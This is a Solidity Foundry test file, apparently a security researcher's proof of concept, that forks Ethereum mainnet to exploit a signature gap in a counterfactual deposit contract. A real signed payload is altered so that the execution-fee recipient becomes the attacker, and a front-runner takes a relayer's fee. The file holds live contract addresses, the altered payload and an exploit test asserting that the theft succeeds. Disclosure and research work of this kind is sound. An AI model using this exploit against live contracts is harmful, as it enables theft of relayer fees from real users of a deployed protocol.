// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.0;

import { Test } from "forge-std/Test.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { ICounterfactualDeposit } from "../../../../contracts/interfaces/ICounterfactualDeposit.sol";
import { ICounterfactualDepositFactory } from "../../../../contracts/interfaces/ICounterfactualDepositFactory.sol";

/**
 * BLACKHEART M12 — LIVE-ROUTE exploitability of the counterfactual execution-fee recipient gap.
 *
 * This PoC runs against a real Ethereum mainnet fork at block 25642306, one block BEFORE a real
 * counterfactual VanillaCCTP execution (tx 0x2f8578bc…, block 25642307) in which the Across relayer
 * 0xf1d1ABa8… collected a 91,600 (0.0916 USDC) execution fee on a counterfactual proxy that held
 * 1,000 USDC and had NO CODE (funds arrived before deployment — the literal counterfactual state).
 *
 * The signed `submitterData` binds routeParamsHash, nonce, amount, executionFee, maxFeeCctp,
 * minFinalityThreshold and signatureDeadline — but NOT `executionFeeRecipient`. An attacker who sees
 * the signed payload (mempool or pending) substitutes their own address as the recipient and lands the
 * transaction first. The real signature still verifies; only the fee destination changes.
 *
 * Every value below is taken verbatim from the real transaction (see
 * research/mission12-across-protocol/evidence/). The leaf reconstructed from `params`+`implementation`
 * was independently verified against the proxy's live `activeRoot()`.
 */
contract BlackheartM12LiveRouteFeeTheftTest is Test {
    address constant FACTORY = 0x9F62dcc4B939485911C4f9b24BdCa4324D6b97d1;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant IMPL = 0x7c91B9D7A20135C597D2c394C9Aaf7667f39272E;
    address constant REAL_RELAYER = 0xf1d1ABa8BD488c0f0b1EA4D2085b243091f9D410;
    uint256 constant FORK_BLOCK = 25642306;

    bytes32 constant SALT = 0x017b000000000000000000000000000000000000000000000000000000000300;
    bytes32 constant INITIAL_ROOT = 0xe7dca4f744d22ca13139da28a47f6f316e0158e9caa92e4381363b8bb8bd042d;

    // Real route params + proof (verified against the proxy's activeRoot()).
    bytes constant PARAMS =
        hex"00000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000013000000000000000000000000b21d281dedb17ae5b501f6aa8256fe38c4e45757000000000000000000000000b21d281dedb17ae5b501f6aa8256fe38c4e4575700000000000000000000000000000000000000000000000000000000000000c0f1873c7800000000000000000000000000000000000000000000000000000000575041b4000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000038636374702d666f727761726400000000000000000000000000000000000000180ffb42115068b274f2d0c23d495cb5444a3bd5fe000000000000000000000000";
    bytes32 constant P0 = 0x0afa3f5a5a06a85136e7cb0eea4d8e2c7e9554030c074299b38e7129ed40eeff;
    bytes32 constant P1 = 0x68a0700cdf743340f638894cad6cd630637905db1a5e900d68ac60db5178224a;
    bytes32 constant P2 = 0x270c304442e1e0b95f9841fc26b0191bc9e4e6ae0440ae7de7bc316156d08d7a;

    // Real signed submitterData (abi.encode(VanillaCCTPSubmitterData)) from a fee-BEARING execution
    // (tx 0x2f8578bc…, block 25642307, real fee 91,600 = 0.0916 USDC, recipient 0xf1d1ABa8…).
    bytes constant FEE_SUBMITTER =
        hex"0000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000003b9aca00000000000000000000000000f1d1aba8bd488c0f0b1ea4d2085b243091f9d41072b0adcfffcb09bc7061c3818926867453a75a9f153eca0f140b146129ea471d00000000000000000000000000000000000000000000000000000000000165d000000000000000000000000000000000000000000000000000000000000526e700000000000000000000000000000000000000000000000000000000000003e8000000000000000000000000000000000000000000000000000000006a6aa5d300000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000041fba20b5df8316b6802099a0d35be331fc2b89194239898ad0923c106675203e23025bb0267bafcf7bc621833ee4c690d219f2926932da86eef955324a36977361b00000000000000000000000000000000000000000000000000000000000000";

    uint256 constant FEE = 91600;

    function _proof() internal pure returns (bytes32[] memory p) {
        p = new bytes32[](3);
        p[0] = P0; p[1] = P1; p[2] = P2;
    }

    /// @dev Replace the `executionFeeRecipient` word (index 2) of the encoded submitterData.
    function _withRecipient(bytes memory sd, address recipient) internal pure returns (bytes memory out) {
        out = bytes.concat(sd);
        uint256 off = 2 * 32; // word 0 = offset(0x20); word 2 = executionFeeRecipient
        for (uint256 i = 0; i < 20; i++) {
            out[off + 12 + i] = bytes20(recipient)[i];
        }
    }

    function setUp() public {
        vm.createSelectFork("ethereum", FORK_BLOCK);
    }

    /// The target is a literal counterfactual: 1,000 USDC held, no code.
    function test_precondition_counterfactual_funded_state() public view {
        address proxy = ICounterfactualDepositFactory(FACTORY).predictAddress(SALT, INITIAL_ROOT);
        assertEq(proxy.code.length, 0, "proxy must not be deployed yet");
        assertEq(IERC20(USDC).balanceOf(proxy), 1_000e6, "proxy must hold 1,000 USDC");
        assertEq(IERC20(USDC).balanceOf(REAL_RELAYER), 352600, "relayer starting balance");
    }

    /// EXPLOIT (fee-bearing): the real, signed 0.0916 USDC fee is redirected to an unprivileged EOA.
    function test_live_route_nonzero_fee_redirected() public {
        address proxy = ICounterfactualDepositFactory(FACTORY).predictAddress(SALT, INITIAL_ROOT);
        address attacker = makeAddr("frontrunner");

        bytes memory stolen = _withRecipient(FEE_SUBMITTER, attacker);
        bytes memory execCall = abi.encodeCall(ICounterfactualDeposit.execute, (IMPL, PARAMS, stolen, _proof()));

        vm.prank(attacker);
        ICounterfactualDepositFactory(FACTORY).deployIfNeededAndExecute(SALT, INITIAL_ROOT, execCall);

        assertEq(IERC20(USDC).balanceOf(attacker), FEE, "attacker receives the real 0.0916 USDC fee");
        assertEq(IERC20(USDC).balanceOf(REAL_RELAYER), 352600, "real relayer receives nothing");
        assertEq(IERC20(USDC).balanceOf(proxy), 0, "burn consumed the rest");
    }

    /// CONTROL: the signature does bind the fee AMOUNT — changing it reverts InvalidSignature.
    /// This isolates the gap to the recipient field alone.
    function test_control_changed_fee_amount_reverts() public {
        address proxy = ICounterfactualDepositFactory(FACTORY).predictAddress(SALT, INITIAL_ROOT);
        address attacker = makeAddr("frontrunner");

        bytes memory tampered = _withRecipient(FEE_SUBMITTER, attacker);
        // overwrite executionFee (word 4) with fee+1
        uint256 feeWordOff = 4 * 32;
        uint256 newFee = FEE + 1;
        for (uint256 i = 0; i < 32; i++) {
            tampered[feeWordOff + i] = bytes32(newFee)[i];
        }
        bytes memory execCall = abi.encodeCall(ICounterfactualDeposit.execute, (IMPL, PARAMS, tampered, _proof()));

        vm.prank(attacker);
        vm.expectRevert();
        ICounterfactualDepositFactory(FACTORY).deployIfNeededAndExecute(SALT, INITIAL_ROOT, execCall);

        assertEq(IERC20(USDC).balanceOf(attacker), 0);
        assertEq(IERC20(USDC).balanceOf(proxy), 1_000e6, "funds untouched on revert");
    }
}
